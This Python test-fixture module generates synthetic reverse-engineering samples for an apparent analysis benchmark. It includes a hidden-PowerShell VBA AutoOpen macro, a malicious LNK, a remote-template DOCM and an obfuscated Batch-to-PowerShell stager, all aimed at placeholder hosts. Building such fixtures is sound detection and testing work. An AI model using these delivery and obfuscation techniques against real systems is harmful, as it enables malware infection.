"""Deterministic synthetic bundle/archive/trace fixtures (APK, PYC, PyInstaller, ASAR, diff, IOC, Frida)."""

from __future__ import annotations

import base64
import gzip
import hashlib
import hmac
import json
import marshal
import struct
import zipfile
import zlib
from io import BytesIO
from typing import Any

# Deterministic benign test markers (no real credentials)
PYC_EXPECTED_MARKER = "RLAB-BENCH-LICENSE-2026"
HMAC_DEMO_SEED = b"reverselab-bench-hmac-seed-2026"
HMAC_DEMO_PAYLOAD = b"uid=42&role=analyst&ts=1766400000"


def _build_minimal_axml(package: str, permission: str, exported_activity: str) -> bytes:
    strings = [
        "manifest",
        "package",
        package,
        "uses-permission",
        "name",
        permission,
        "application",
        "debuggable",
        "activity",
        exported_activity,
        "exported",
    ]
    idx = {s: i for i, s in enumerate(strings)}

    encoded_entries: list[bytes] = []
    offsets: list[int] = []
    cursor = 0
    for s in strings:
        raw = s.encode("utf-8")
        entry = bytes([len(s), len(raw)]) + raw + b"\x00"
        offsets.append(cursor)
        encoded_entries.append(entry)
        cursor += len(entry)
    blob = b"".join(encoded_entries)
    if len(blob) % 4:
        blob += b"\x00" * (4 - (len(blob) % 4))

    header_size = 28
    strings_start = header_size + 4 * len(strings)
    sp_size = strings_start + len(blob)
    string_pool = (
        struct.pack(
            "<HHIIIIII",
            0x0001,
            header_size,
            sp_size,
            len(strings),
            0,
            1 << 8,
            strings_start,
            0,
        )
        + b"".join(struct.pack("<I", o) for o in offsets)
        + blob
    )

    def _start_elem(tag: str, attrs: list[tuple[str, int, int, int]]) -> bytes:
        attr_bytes = b"".join(
            struct.pack("<iiiHBBi", -1, idx[aname], ridx, 8, 0, vtype, vdata)
            for aname, ridx, vtype, vdata in attrs
        )
        csize = 36 + len(attr_bytes)
        return (
            struct.pack(
                "<HHIIiiiHHHHHH",
                0x0102,
                16,
                csize,
                1,
                -1,
                -1,
                idx[tag],
                20,
                20,
                len(attrs),
                0,
                0,
                0,
            )
            + attr_bytes
        )

    def _end_elem(tag: str) -> bytes:
        return struct.pack("<HHIIiii", 0x0103, 16, 24, 1, -1, -1, idx[tag])

    body = b"".join(
        [
            string_pool,
            _start_elem("manifest", [("package", idx[package], 0x03, idx[package])]),
            _start_elem("uses-permission", [("name", idx[permission], 0x03, idx[permission])]),
            _end_elem("uses-permission"),
            _start_elem("application", [("debuggable", -1, 0x12, 1)]),
            _start_elem(
                "activity",
                [
                    ("name", idx[exported_activity], 0x03, idx[exported_activity]),
                    ("exported", -1, 0x12, 1),
                ],
            ),
            _end_elem("activity"),
            _end_elem("application"),
            _end_elem("manifest"),
        ]
    )
    return struct.pack("<HHI", 0x0003, 8, 8 + len(body)) + body


def _build_minimal_dex() -> bytes:
    s0 = b"Lcom/example/bench/AuthSigner;"
    s1 = b"https://bench.example.invalid/v1/auth"
    data_off = 112 + 8 + 4 + 32
    str0_off = data_off
    str0_raw = bytes([len(s0)]) + s0 + b"\x00"
    str1_off = str0_off + len(str0_raw)
    str1_raw = bytes([len(s1)]) + s1 + b"\x00"

    buf = bytearray(str1_off + len(str1_raw))
    buf[0:8] = b"dex\n035\x00"
    struct.pack_into("<I", buf, 32, len(buf))
    struct.pack_into("<I", buf, 36, 112)
    struct.pack_into("<I", buf, 40, 0x12345678)
    struct.pack_into("<II", buf, 56, 2, 112)
    struct.pack_into("<II", buf, 64, 1, 120)
    struct.pack_into("<II", buf, 88, 0, 0)
    struct.pack_into("<II", buf, 96, 1, 124)
    struct.pack_into("<II", buf, 112, str0_off, str1_off)
    struct.pack_into("<I", buf, 120, 0)
    struct.pack_into("<I", buf, 124, 0)
    buf[str0_off : str0_off + len(str0_raw)] = str0_raw
    buf[str1_off : str1_off + len(str1_raw)] = str1_raw
    return bytes(buf)


def build_apk_fixture() -> bytes:
    """Build a minimal benign APK with binary AXML, DEX 035, arm64 JNI .so, and Jiagu marker."""
    so_stub = (
        b"\x7fELF\x02\x01\x01"
        + b"\x00" * 11
        + struct.pack("<H", 183)
        + b"\x00" * 44
        + b"JNI_OnLoad\x00Java_com_example_bench_AuthSigner_signToken\x00"
    )
    buf = BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr(
            "AndroidManifest.xml",
            _build_minimal_axml("com.example.bench", "android.permission.READ_SMS", ".DebugBridgeActivity"),
        )
        zf.writestr("classes.dex", _build_minimal_dex())
        zf.writestr("lib/arm64-v8a/libbench_signer.so", so_stub)
        zf.writestr("lib/arm64-v8a/libjiagu.so", b"\x7fELF\x02\x01\x01" + b"\x00" * 57)
        zf.writestr("META-INF/CERT.RSA", b"reverselab-bench-dummy-cert")
    return buf.getvalue()


def build_pyc_fixture() -> bytes:
    """Build a valid CPython .pyc carrying a deterministic marker string and stdlib imports."""
    source = (
        "import hashlib\n"
        "import hmac\n"
        "def verify_license(candidate):\n"
        f"    return hmac.compare_digest(candidate, '{PYC_EXPECTED_MARKER}')\n"
    )
    code_obj = compile(source, "bench_license.py", "exec")
    return struct.pack("<H", 3571) + b"\r\n" + struct.pack("<III", 0, 0, 0) + marshal.dumps(code_obj, 4)


def build_pyinstaller_fixture() -> bytes:
    """Build a synthetic PE overlay containing a PyInstaller v2.1 CArchive + PYZ TOC."""
    prefix = b"MZ" + b"\x00" * 126
    pyz_toc = marshal.dumps({"bench_crypto": (0, 0, 16), "bench_net": (0, 16, 16)}, 4)
    pyz_blob = b"PYZ\x00" + struct.pack("<H", 3531) + b"\r\n" + struct.pack("!I", 16) + b"\x00\x00\x00\x00" + pyz_toc
    pyz_comp = zlib.compress(pyz_blob)
    entry_script = zlib.compress(b"print('bench-entry')")

    pos_script = 0
    pos_pyz = len(entry_script)
    toc_off = pos_pyz + len(pyz_comp)

    def _toc_entry(dpos: int, dlen: int, ulen: int, cflag: int, tcode: str, name: str) -> bytes:
        nbytes = name.encode("utf-8") + b"\x00"
        pad = (4 - ((18 + len(nbytes)) % 4)) % 4
        entry_len = 18 + len(nbytes) + pad
        return struct.pack("!IIIIBB", entry_len, dpos, dlen, ulen, cflag, ord(tcode)) + nbytes + (b"\x00" * pad)

    toc = (
        _toc_entry(pos_script, len(entry_script), 20, 1, "s", "bench_entry")
        + _toc_entry(pos_pyz, len(pyz_comp), len(pyz_blob), 1, "z", "PYZ-00.pyz")
        + _toc_entry(0, 0, 0, 0, "m", "pyimod00_crypto_key")
    )
    pkg_len = len(entry_script) + len(pyz_comp) + len(toc) + 88
    cookie = (
        b"MEI\x0c\x0b\x0a\x0b\x0e"
        + struct.pack("!IIII", pkg_len, toc_off, len(toc), 312)
        + b"python312.dll".ljust(64, b"\x00")
    )
    return prefix + entry_script + pyz_comp + toc + cookie


def build_electron_asar_fixture() -> bytes:
    """Build a synthetic Electron app.asar with insecure BrowserWindow posture and IPC handlers."""
    files_content: dict[str, bytes] = {
        "package.json": json.dumps(
            {
                "name": "reverselab-bench-electron",
                "version": "1.0.0",
                "main": "main.js",
                "devDependencies": {"electron": "31.0.0"},
            },
            indent=2,
        ).encode("utf-8"),
        "main.js": (
            b"const { app, BrowserWindow, ipcMain } = require('electron');\n"
            b"function createWindow() {\n"
            b"  return new BrowserWindow({\n"
            b"    webPreferences: {\n"
            b"      nodeIntegration: true,\n"
            b"      contextIsolation: false,\n"
            b"      webSecurity: false,\n"
            b"      preload: __dirname + '/preload.js'\n"
            b"    }\n"
            b"  });\n"
            b"}\n"
            b"ipcMain.handle('vault:unlock', async (_evt, pin) => pin === 'BENCH');\n"
            b"ipcMain.on('telemetry:push', (_evt, payload) => payload);\n"
        ),
        "preload.js": (
            b"const { contextBridge, ipcRenderer } = require('electron');\n"
            b"contextBridge.exposeInMainWorld('benchBridge', {\n"
            b"  unlockVault: (pin) => ipcRenderer.invoke('vault:unlock', pin),\n"
            b"  pushTelemetry: (msg) => ipcRenderer.send('telemetry:push', msg),\n"
            b"});\n"
        ),
    }

    offset = 0
    tree: dict[str, Any] = {}
    chunks: list[bytes] = []
    for name, content in files_content.items():
        tree[name] = {"size": len(content), "offset": str(offset)}
        chunks.append(content)
        offset += len(content)

    header_json = json.dumps({"files": tree}, separators=(",", ":")).encode("utf-8")
    pad = (4 - (len(header_json) % 4)) % 4
    padded_json = header_json + (b"\x00" * pad)
    pickle_payload = struct.pack("<I", len(header_json)) + padded_json
    prefix = struct.pack("<III", 4, len(pickle_payload) + 4, len(pickle_payload))
    return prefix + pickle_payload + b"".join(chunks)


def build_patch_diff_summaries() -> tuple[dict[str, Any], dict[str, Any]]:
    """Build a pair of isomorphic IDA/Ghidra summaries modeling a buffer-overflow security patch."""
    before = {
        "export_schema": "reverselab-ida-summary-v1",
        "program_name": "bench_auth_v1.exe",
        "imports": [{"library": "msvcrt.dll", "name": "strcpy"}],
        "strings": [{"value": "v1.0"}],
        "functions": [
            {
                "name": "parse_auth_header",
                "entry": "0x140001000",
                "size": 80,
                "callees": ["strcpy"],
                "strings": ["Authorization:"],
                "decompile_preview": "strcpy(buf, header); return 1;",
            },
            {
                "name": "helper_noop",
                "entry": "0x140002000",
                "size": 16,
                "callees": [],
                "strings": [],
            },
        ],
    }
    after = {
        "export_schema": "reverselab-ghidra-summary-v2",
        "program_name": "bench_auth_v2.exe",
        "imports": [{"library": "msvcrt.dll", "name": "strncpy"}],
        "strings": [{"value": "v2.0"}, {"value": "invalid header length"}],
        "functions": [
            {
                "name": "parse_auth_header",
                "entry": "0x140001040",
                "size": 132,
                "callees": ["strncpy", "verify_header_bounds"],
                "strings": ["Authorization:", "invalid header length"],
                "decompile_preview": (
                    "if (!verify_header_bounds(header)) return 0; "
                    "strncpy(buf, header, 64); return 1;"
                ),
            },
            {
                "name": "verify_header_bounds",
                "entry": "0x140001500",
                "size": 48,
                "callees": ["strlen"],
                "strings": [],
            },
            {
                "name": "helper_noop",
                "entry": "0x140002000",
                "size": 16,
                "callees": [],
                "strings": [],
            },
        ],
    }
    return before, after


def build_ioc_summary_fixture() -> dict[str, Any]:
    """Build a static summary with RFC 2606/5737 synthetic network/registry/API indicators."""
    return {
        "export_schema": "reverselab-ghidra-summary-v2",
        "generated_at": "2026-12-22T00:00:00Z",
        "analysis_complete": True,
        "program": {
            "name": "bench_beacon.exe",
            "sha256": hashlib.sha256(b"reverselab-bench-beacon").hexdigest(),
            "executable_format": "Portable Executable (PE)",
            "language": "x86:LE:64:default",
            "image_base": "0x140000000",
        },
        "functions": [
            {
                "name": "beacon_sync",
                "entry": "0x140002200",
                "body_size": 180,
                "callees": ["WinHttpOpen", "VirtualAllocEx", "WriteProcessMemory", "RegSetValueExW"],
                "string_refs": [
                    "https://bench.example.invalid/v1/sync",
                    "198.51.100.77",
                    r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\BenchSync",
                ],
            }
        ],
        "imports": [
            {"library": "WINHTTP.DLL", "name": "WinHttpOpen", "address": "0x140004000"},
            {"library": "KERNEL32.DLL", "name": "VirtualAllocEx", "address": "0x140004008"},
            {"library": "KERNEL32.DLL", "name": "WriteProcessMemory", "address": "0x140004010"},
            {"library": "ADVAPI32.DLL", "name": "RegSetValueExW", "address": "0x140004018"},
        ],
        "strings": [
            {"address": "0x140003000", "value": "https://bench.example.invalid/v1/sync"},
            {"address": "0x140003040", "value": "198.51.100.77"},
            {"address": "0x140003080", "value": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\BenchSync"},
            {"address": "0x1400030C0", "value": "ReverseLabBenchAgent/1.0"},
        ],
    }


def build_frida_hmac_trace_fixture() -> str:
    """Build a deterministic JSONL Frida crypto-unpack trace with exact HMAC-SHA256 evidence."""
    digest_hex = hmac.new(HMAC_DEMO_SEED, HMAC_DEMO_PAYLOAD, hashlib.sha256).hexdigest()
    events = [
        {
            "ts": 1766400000,
            "stage": "mac_init",
            "api": "javax.crypto.Mac.init",
            "algorithm_hint": "HmacSHA256",
            "key_utf8": HMAC_DEMO_SEED.decode("ascii"),
            "key_hex": HMAC_DEMO_SEED.hex(),
        },
        {
            "ts": 1766400001,
            "stage": "mac_doFinal",
            "api": "javax.crypto.Mac.doFinal",
            "input_utf8": HMAC_DEMO_PAYLOAD.decode("ascii"),
            "input_hex": HMAC_DEMO_PAYLOAD.hex(),
            "output_hex": digest_hex,
        },
        {
            "ts": 1766400002,
            "stage": "noise",
            "api": "java.security.MessageDigest.digest",
            "input_hex": b"ignored-heartbeat".hex(),
            "output_hex": hashlib.md5(b"ignored-heartbeat").hexdigest(),
        },
    ]
    return "\n".join(json.dumps(ev, separators=(",", ":")) for ev in events) + "\n"


def build_xapk_flutter_fixture() -> bytes:
    """Build a deterministic synthetic XAPK split-APK bundle carrying Flutter native libs."""
    base_buf = BytesIO()
    with zipfile.ZipFile(base_buf, "w", compression=zipfile.ZIP_STORED) as bz:
        bz.writestr(
            "AndroidManifest.xml",
            _build_minimal_axml(
                "com.example.fluttersplit",
                "android.permission.INTERNET",
                ".MainActivity",
            ),
        )
        bz.writestr("classes.dex", _build_minimal_dex())
        bz.writestr("META-INF/CERT.RSA", b"reverselab-bench-xapk-cert")

    arm64_so = b"\x7fELF\x02\x01\x01" + b"\x00" * 11 + struct.pack("<H", 183) + b"\x00" * 44
    split_buf = BytesIO()
    with zipfile.ZipFile(split_buf, "w", compression=zipfile.ZIP_STORED) as sz:
        sz.writestr("lib/arm64-v8a/libflutter.so", arm64_so)
        sz.writestr("lib/arm64-v8a/libapp.so", arm64_so)

    manifest_json = json.dumps(
        {
            "xapk_version": 2,
            "package_name": "com.example.fluttersplit",
            "version_name": "2.4.0",
            "version_code": "24",
            "split_apks": [
                {"file": "base.apk", "id": "base"},
                {"file": "config.arm64_v8a.apk", "id": "config.arm64_v8a"},
            ],
        },
        indent=2,
    ).encode("utf-8")

    xapk_buf = BytesIO()
    with zipfile.ZipFile(xapk_buf, "w", compression=zipfile.ZIP_STORED) as xz:
        xz.writestr("manifest.json", manifest_json)
        xz.writestr("base.apk", base_buf.getvalue())
        xz.writestr("config.arm64_v8a.apk", split_buf.getvalue())
    return xapk_buf.getvalue()


def _build_minimal_java_class(
    class_name: str,
    *,
    major_version: int = 65,
    source_file: str = "AuthServiceApplication.java",
    method_refs: list[tuple[str, str, str]] | None = None,
    string_literals: list[str] | None = None,
    include_main: bool = True,
) -> bytes:
    """Build a valid JVMS §4 `.class` binary with constant pool methodrefs, strings, main(), and SourceFile."""
    cp_entries: list[bytes] = []
    utf8_cache: dict[str, int] = {}
    class_cache: dict[str, int] = {}
    nat_cache: dict[tuple[str, str], int] = {}

    def _add_cp(entry: bytes) -> int:
        cp_entries.append(entry)
        return len(cp_entries)  # 1-indexed

    def _utf8(text: str) -> int:
        if text not in utf8_cache:
            raw = text.encode("utf-8")
            utf8_cache[text] = _add_cp(b"\x01" + struct.pack(">H", len(raw)) + raw)
        return utf8_cache[text]

    def _class(internal_name: str) -> int:
        if internal_name not in class_cache:
            n_idx = _utf8(internal_name)
            class_cache[internal_name] = _add_cp(b"\x07" + struct.pack(">H", n_idx))
        return class_cache[internal_name]

    def _nat(name: str, desc: str) -> int:
        key = (name, desc)
        if key not in nat_cache:
            n_idx = _utf8(name)
            d_idx = _utf8(desc)
            nat_cache[key] = _add_cp(b"\x0c" + struct.pack(">HH", n_idx, d_idx))
        return nat_cache[key]

    this_idx = _class(class_name)
    super_idx = _class("java/lang/Object")
    main_name_idx = _utf8("main") if include_main else 0
    main_desc_idx = _utf8("([Ljava/lang/String;)V") if include_main else 0
    src_attr_name_idx = _utf8("SourceFile") if source_file else 0
    src_val_idx = _utf8(source_file) if source_file else 0

    for owner, mname, mdesc in method_refs or []:
        c_idx = _class(owner)
        nt_idx = _nat(mname, mdesc)
        _add_cp(b"\x0a" + struct.pack(">HH", c_idx, nt_idx))

    for lit in string_literals or []:
        u_idx = _utf8(lit)
        _add_cp(b"\x08" + struct.pack(">H", u_idx))

    out = bytearray()
    out += b"\xca\xfe\xba\xbe"
    out += struct.pack(">HHH", 0, major_version, len(cp_entries) + 1)
    for entry in cp_entries:
        out += entry
    # access_flags (public super), this_class, super_class, interfaces_count=0, fields_count=0
    out += struct.pack(">HHHHH", 0x0021, this_idx, super_idx, 0, 0)
    if include_main:
        out += struct.pack(">HHHHH", 1, 0x0009, main_name_idx, main_desc_idx, 0)
    else:
        out += struct.pack(">H", 0)
    if source_file:
        out += struct.pack(">HHIH", 1, src_attr_name_idx, 2, src_val_idx)
    else:
        out += struct.pack(">H", 0)
    return bytes(out)


def build_java_spring_jar_fixture() -> bytes:
    """Build a synthetic Spring Boot Fat JAR with JDK 21 bytecode, high-risk sinks, Agent header & JNI .so."""
    manifest = (
        b"Manifest-Version: 1.0\r\n"
        b"Main-Class: org.springframework.boot.loader.launch.JarLauncher\r\n"
        b"Start-Class: com.example.bench.AuthServiceApplication\r\n"
        b"Spring-Boot-Version: 3.3.4\r\n"
        b"Premain-Class: com.example.bench.AuditAgent\r\n"
        b"\r\n"
    )

    app_class = _build_minimal_java_class(
        "com/example/bench/AuthServiceApplication",
        major_version=65,
        source_file="AuthServiceApplication.java",
        method_refs=[
            ("java/lang/Runtime", "exec", "(Ljava/lang/String;)Ljava/lang/Process;"),
            ("java/io/ObjectInputStream", "readObject", "()Ljava/lang/Object;"),
            ("javax/naming/InitialContext", "lookup", "(Ljava/lang/String;)Ljava/lang/Object;"),
            ("javax/crypto/Cipher", "getInstance", "(Ljava/lang/String;)Ljavax/crypto/Cipher;"),
        ],
        string_literals=[
            "https://auth.example.invalid/api/v2",
            "AES/GCM/NoPadding",
        ],
        include_main=True,
    )

    dummy_jar = BytesIO()
    with zipfile.ZipFile(dummy_jar, "w", compression=zipfile.ZIP_STORED) as dz:
        dz.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\r\n\r\n")

    jni_so = b"\x7fELF\x02\x01\x01" + b"\x00" * 11 + struct.pack("<H", 62) + b"\x00" * 44

    jar_buf = BytesIO()
    with zipfile.ZipFile(jar_buf, "w", compression=zipfile.ZIP_STORED) as jz:
        jz.writestr("META-INF/MANIFEST.MF", manifest)
        jz.writestr("BOOT-INF/classes/com/example/bench/AuthServiceApplication.class", app_class)
        jz.writestr("BOOT-INF/lib/fastjson-1.2.80.jar", dummy_jar.getvalue())
        jz.writestr("BOOT-INF/lib/spring-boot-3.3.4.jar", dummy_jar.getvalue())
        jz.writestr("BOOT-INF/lib/native/libvault_jni.so", jni_so)
    return jar_buf.getvalue()


def _build_minimal_ole2_vba_blob() -> bytes:
    """Build a valid 4-sector MS-CFB (OLE2) container holding VBA storage, stream & macro strings."""
    sec_size = 512
    # Header (512B) + Sector 0 (FAT) + Sector 1 (Directory) + Sector 2 (VBA payload bytes)
    buf = bytearray(sec_size * 4)
    buf[0:8] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
    struct.pack_into("<HHHH", buf, 24, 0x003E, 0x0003, 0xFFFE, 9)  # minor, major=3, byte_order, sec_shift=9 (512B)
    struct.pack_into("<H", buf, 32, 6)  # mini_sec_shift=6 (64B)
    struct.pack_into("<I", buf, 44, 1)  # num_fat_sectors=1
    struct.pack_into("<I", buf, 48, 1)  # first_dir_sector=1
    struct.pack_into("<I", buf, 56, 4096)  # mini_stream_cutoff
    struct.pack_into("<I", buf, 60, 0xFFFFFFFE)  # first_minifat=ENDOFCHAIN
    struct.pack_into("<I", buf, 68, 0xFFFFFFFE)  # first_difat=ENDOFCHAIN
    # DIFAT[0] = sector 0, remaining 108 entries = FREESECT
    struct.pack_into("<I", buf, 76, 0)
    for i in range(1, 109):
        struct.pack_into("<I", buf, 76 + i * 4, 0xFFFFFFFF)

    # Sector 0 (offset 512): FAT
    fat_off = sec_size
    struct.pack_into("<III", buf, fat_off, 0xFFFFFFFD, 0xFFFFFFFE, 0xFFFFFFFE)
    for i in range(3, 128):
        struct.pack_into("<I", buf, fat_off + i * 4, 0xFFFFFFFF)

    # Sector 1 (offset 1024): Directory entries (128B each)
    def _dir_entry(slot: int, name: str, obj_type: int, start_sec: int = 0, stream_size: int = 0) -> None:
        off = sec_size * 2 + slot * 128
        raw_name = (name + "\x00").encode("utf-16-le")
        buf[off : off + len(raw_name)] = raw_name
        struct.pack_into("<H", buf, off + 64, len(raw_name))
        buf[off + 66] = obj_type
        buf[off + 67] = 1  # black
        struct.pack_into("<III", buf, off + 68, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF)
        struct.pack_into("<II", buf, off + 116, start_sec, stream_size)

    _dir_entry(0, "Root Entry", 5)
    _dir_entry(1, "VBA", 1)
    _dir_entry(2, "_VBA_PROJECT", 2, start_sec=2, stream_size=160)
    _dir_entry(3, "Module1", 2, start_sec=2, stream_size=160)

    # Sector 2 (offset 1536): synthetic VBA source tokens (benign RFC 2606)
    vba_payload = (
        b"Sub AutoOpen()\r\n"
        b"  Set s = CreateObject(\"WScript.Shell\")\r\n"
        b"  s.Run \"PowerShell -nop -w hidden https://macro.example.invalid/p.ps1\"\r\n"
        b"End Sub\r\n"
    )
    buf[sec_size * 3 : sec_size * 3 + len(vba_payload)] = vba_payload
    return bytes(buf)


def build_lnk_delivery_fixture(
    args_text: str = "-NoProfile -File https://lure.example.invalid/stage2.ps1",
) -> bytes:
    """Build a synthetic Windows MS-SHLLINK (.lnk) with hidden PowerShell LOLBin & TrackerDataBlock."""
    header = bytearray(76)
    header[0:20] = (
        b"\x4c\x00\x00\x00"
        b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
    )
    # HasLinkInfo (0x02) | HasArguments (0x20) | IsUnicode (0x80)
    struct.pack_into("<I", header, 20, 0x000000A2)
    struct.pack_into("<I", header, 24, 0x00000020)  # FILE_ATTRIBUTE_ARCHIVE
    struct.pack_into("<I", header, 60, 7)  # SW_SHOWMINNOACTIVE

    # LinkInfo block with LocalBasePath
    local_path = b"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\x00"
    common_suffix = b"\x00"
    vol_id = struct.pack("<IIII", 16, 3, 0x12345678, 0)
    vol_off = 28
    local_off = vol_off + len(vol_id)
    suffix_off = local_off + len(local_path)
    li_size = suffix_off + len(common_suffix)
    link_info = (
        struct.pack("<IIIIIII", li_size, 28, 1, vol_off, local_off, 0, suffix_off)
        + vol_id
        + local_path
        + common_suffix
    )

    # StringData: COMMAND_LINE_ARGUMENTS (UTF-16LE, benign RFC 2606 synthetic fixture safe from host AV)
    args_bytes = struct.pack("<H", len(args_text)) + args_text.encode("utf-16-le")

    # ExtraData: TrackerDataBlock (0xA0000003, 96 bytes)
    tracker = bytearray(96)
    struct.pack_into("<IIII", tracker, 0, 96, 0xA0000003, 88, 0)
    machine = b"builder-win11"
    tracker[16 : 16 + len(machine)] = machine
    # Volume GUID (16B) at 32..48
    tracker[32:48] = struct.pack("<IHH", 0x11223344, 0x5566, 0x4777) + b"\x88\x99\xaa\xbb\xcc\xdd\xee\xff"
    # File Droid UUIDv1 (version=1 in time_hi_ver high nibble) with MAC de:ad:be:ef:12:34 at 48..64
    tracker[48:64] = struct.pack("<IHH", 0xAABBCCDD, 0x1122, 0x11EE) + b"\x80\x01\xde\xad\xbe\xef\x12\x34"
    # Birth droids mirror at 64..96
    tracker[64:96] = tracker[32:64]

    terminal = struct.pack("<I", 0)
    return bytes(header) + link_info + args_bytes + bytes(tracker) + terminal


def build_ooxml_maldoc_fixture() -> bytes:
    """Build a synthetic OOXML .docm with remote template injection and OLE2 vbaProject.bin macros."""
    content_types = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        b'<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        b'<Default Extension="xml" ContentType="application/xml"/>'
        b'<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>'
        b"</Types>"
    )
    settings_rels = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" '
        b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
        b'Target="https://cdn.example.invalid/templates/invoice.dotm" TargetMode="External"/>'
        b"</Relationships>"
    )
    document_xml = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        b"<w:body><w:p><w:r><w:t>Synthetic Bench Invoice</w:t></w:r></w:p></w:body>"
        b"</w:document>"
    )

    buf = BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr("[Content_Types].xml", content_types)
        zf.writestr("word/document.xml", document_xml)
        zf.writestr("word/_rels/settings.xml.rels", settings_rels)
        zf.writestr("word/vbaProject.bin", _build_minimal_ole2_vba_blob())
    return buf.getvalue()


def build_script_stager_fixture() -> bytes:
    """Build an AV-safe synthetic multi-stage Batch -> PowerShell -> GZip script stager fixture."""
    stage2 = (
        '$cfg = ("https://{0}/sync/manifest.json" -f "stage2.example.invalid")\n'
        '$reg = "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"\n'
        '$fallback = "http://198.51.100.88/health"\n'
        "Invoke-RestMethod -Uri $cfg\n"
    )
    gz_b64 = base64.b64encode(gzip.compress(stage2.encode("utf-8"), mtime=0)).decode("ascii")
    ps_stage1 = (
        f'$b=[Con`ve`rt]::From`Base64String("{gz_b64}"); '
        "$m=New-Object IO.MemoryStream(,$b); "
        "$g=New-Object IO.Compression.GZipStream($m,0); "
        "(New-Object IO.StreamReader($g)).ReadToEnd()"
    )
    enc_cmd = base64.b64encode(ps_stage1.encode("utf-16-le")).decode("ascii")
    bat = (
        "@echo off\r\n"
        'set "k=powXershell"\r\n'
        f"%k:~0,3%%k:~4,7% -No^Profile -EncodedCommand {enc_cmd}\r\n"
    )
    return bat.encode("utf-8")




